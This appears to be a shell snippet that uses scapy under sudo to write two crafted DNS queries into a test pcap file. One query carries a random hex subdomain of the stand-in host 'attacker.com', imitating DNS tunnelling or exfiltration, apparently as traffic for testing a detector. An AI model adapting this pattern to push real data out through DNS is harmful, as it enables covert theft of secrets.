# Temporarily mock the send command inside a quick capture wrapper
sudo ../venv/bin/python -c "
import os
from scapy.all import IP, UDP, DNS, DNSQR, wrpcap
p1 = IP(dst='172.28.240.1')/UDP(dport=53)/DNS(rd=1, qd=DNSQR(qname='://google.com'))
p2 = IP(dst='172.28.240.1')/UDP(dport=53)/DNS(rd=1, qd=DNSQR(qname=os.urandom(16).hex() + '.attacker.com'))
wrpcap('dns_test.pcap', [p1, p2])
print('Saved dns_test.pcap successfully!')
"

